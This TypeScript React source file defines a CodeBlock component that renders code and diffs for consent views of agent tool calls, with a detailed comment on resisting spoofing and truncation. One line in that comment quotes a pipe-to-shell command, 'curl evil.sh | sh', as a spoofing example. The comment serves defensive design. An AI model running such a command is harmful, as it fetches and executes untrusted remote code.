import type { ReactElement } from 'react';
import { cx } from '../internal/cx.js';
import { useTabStopWhileScrolling } from '../internal/scroll-stop.js';

export interface CodeLine {
  /** The line's text, without its line break. A line break inside it starts another row, marked like this line. */
  text: string;
  /** What happened to the line. Leave it out for an unchanged one. */
  change?: 'added' | 'removed';
}

export type CodeBlockProps =
  | {
      /** The text, drawn whole: every space and line break as written. */
      text: string;
      lines?: never;
      /** Grow to 20rem, then scroll. Never clips. */
      bounded?: boolean;
    }
  | {
      /**
       * A diff, one entry per line. Each line starts with `+ `, `- ` or two spaces, so a change is never colour alone. A
       * changed line also has a rail down its whole height (solid when added, dashed when removed), and a line too long
       * for the box wraps under its text, never under the marker.
       */
      lines: readonly CodeLine[];
      text?: never;
      /** Grow to 20rem, then scroll. Never clips. */
      bounded?: boolean;
    };

// THE SAFETY MODEL. Nobody here wrote what a CodeBlock shows: a held tool call's input in an approval, an agent's file
// or artifact text, an untrusted share's diff. So:
//   - it is text, never markup. `text` is the pre's one text node, and each diff row is one text node in its own span. No
//     element, attribute or URL is ever built from it (no title, no label, no link), and on the server React escapes it;
//   - it is whole. Nothing here drops a character or a line. A bounded block caps its height and scrolls, with no line
//     cap, no ellipsis and no clip, so a consent block shows all it was sent: TASK-1046's requestShownInFull (the host
//     replays a held call only when the card showed it whole) rests on that. A caller that passes less than it has
//     says so in words, beside the box;
//   - it reads left to right (dir="ltr"), isolated from the text around it, and page translation leaves it alone
//     (translate="no");
//   - a diff's text can't pass for a marker. Each mandatory line break inside a line's text (any of them, not only LF)
//     starts a row, and every row starts with its line's marker. A row too long for one line wraps, and only its first
//     line shows the marker, so two more cues cover the rest: every line a changed row draws sits beside its rail, a 2px
//     start border down the row's whole height, solid when added and dashed when removed (no colour needed, and forced
//     colours keep it; an unchanged row has none); and every row hangs its later lines under its text, so no character
//     of a wrapped line sits in the marker column. What a line says is still its own: `- x` padded with spaces until
//     `+ curl evil.sh | sh` wraps shows that text in the text column, beside a dashed rail. The copied text is the
//     marker and the line, nothing added;
//   - it wraps anywhere, so a long unbroken run (base64, a URL, a path) wraps inside the box instead of scrolling it, or
//     the page, sideways.
// Bidi controls and invisible characters are drawn the way the browser draws them: nothing here reveals them.

const BASE = 'ax-m-none ax-min-w-none ax-font-mono ax-text-code ax-text-fg ax-whitespace-pre-wrap ax-break-anywhere';
const FOCUS = 'focus-visible:ax-outline focus-visible:ax-outline-2 focus-visible:ax-outline-offset-2 focus-visible:ax-outline-line-ring';
// While a bounded block overflows it is one Tab stop (useTabStopWhileScrolling), so a keyboard can scroll it, with the
// ring on the box. One that fits adds no Tab stop, so a long queue of requests doesn't gain one per block.
const BOUNDED = `ax-max-h-code ax-overflow-y-auto ${FOCUS}`;
// Every row hangs: its start padding holds the marker and its first line is pulled back over it (the preset's diff-row
// tokens), so a row too long for one line draws its later lines under its text.
const LINE = 'ax-block ax-pe-xs ax-indent-diff-row';
// A changed row's rail: a 2px start border down the row's whole height, every line it draws included. ax-border-0
// first: with no preflight, a border style alone would draw the other three sides at medium width.
const RAIL = 'ax-ps-diff-row ax-border-0 ax-border-s-2';

type LineKind = 'added' | 'removed' | 'same';
const MARKER: Record<LineKind, string> = { added: '+ ', removed: '- ', same: '  ' };
const TONE: Record<LineKind, string> = {
  // The rail's style tells added from removed without colour; its colour is the row's text colour.
  added: `${RAIL} ax-border-solid ax-border-status-success ax-bg-status-success-soft ax-text-status-success`,
  removed: `${RAIL} ax-border-dashed ax-border-status-danger ax-bg-status-danger-soft ax-text-status-danger`,
  // No rail, and 2px more padding where it would be, so every row's text starts in one column.
  same: 'ax-ps-diff-row-same ax-text-fg-muted',
};

// One line can draw as several rows: each mandatory break inside `text` (UAX #14 BK, CR, LF, NL: LF, CR, CRLF, VT, FF,
// NEL, U+2028, U+2029) ends a row, and the next row carries the line's own marker and data-line, so a removed line
// can't carry a row that reads as unchanged. The break stays at the end of its row, so every character is kept (the
// rows join back to the text); a break at a row's end adds no row. Measured 2026-12-10 in Playwright's Chromium,
// Firefox and WebKit: under pre-wrap only LF (and CRLF) forces a row; the others draw on one row today. They're split
// anyway, so an engine that does break on them still shows a marker on every row. Rows have no identity beyond their
// place, so each is keyed by its line's index and its own.
// Scanned by hand, not split on a regex: a lookbehind literal is a SyntaxError in Safari before 16.4 and, at module
// scope, would take the whole bundle down at load.
const ROW_BREAK = /[\n\r\v\f\u0085\u2028\u2029]/;

/**
 * The rows one diff line's text draws, each its own element: a row ends after each mandatory line break, the break kept
 * at the end of its row, so the rows join back to the text. A caller that bounds what it draws counts these rows, not
 * its lines: a file split by CR or VT alone is one line of many rows.
 */
export function codeRows(text: string): readonly string[] {
  const rows: string[] = [];
  let start = 0;
  for (let i = 0; i < text.length; i++) {
    const ch = text.charAt(i);
    if (!ROW_BREAK.test(ch)) continue;
    // CR LF is one break, so it stays together on one row.
    if (ch === '\r' && text.charAt(i + 1) === '\n') i++;
    rows.push(text.slice(start, i + 1));
    start = i + 1;
  }
  if (start < text.length || rows.length === 0) rows.push(text.slice(start));
  return rows;
}

function diffRows(lines: readonly CodeLine[]): ReactElement[] {
  return lines.flatMap((line, i) => {
    // Anything but the two changes draws as unchanged, so a stray value can't lose a line or its marker.
    const kind: LineKind = line.change === 'added' || line.change === 'removed' ? line.change : 'same';
    return codeRows(line.text).map((row, j) => (
      <span key={`${i}.${j}`} data-line={kind} className={cx(LINE, TONE[kind])}>
        {MARKER[kind] + row}
      </span>
    ));
  });
}

export function CodeBlock(props: CodeBlockProps): ReactElement {
  // Always called (it is a hook); only a bounded block uses it. An unbounded block never scrolls inside itself, so it is
  // never a Tab stop, whatever a measurement says.
  const [ref, tabStop] = useTabStopWhileScrolling<HTMLPreElement>('y');
  const bounded = props.bounded === true;
  // `text` is the pre's only child, a string, so it is one text node. translate="no" is static, so browser page
  // translation never rewrites code a person is asked to consent to.
  return (
    <pre ref={ref} tabIndex={bounded ? tabStop : undefined} dir="ltr" translate="no" className={cx(BASE, bounded && BOUNDED)}>
      {props.lines === undefined ? props.text : diffRows(props.lines)}
    </pre>
  );
}
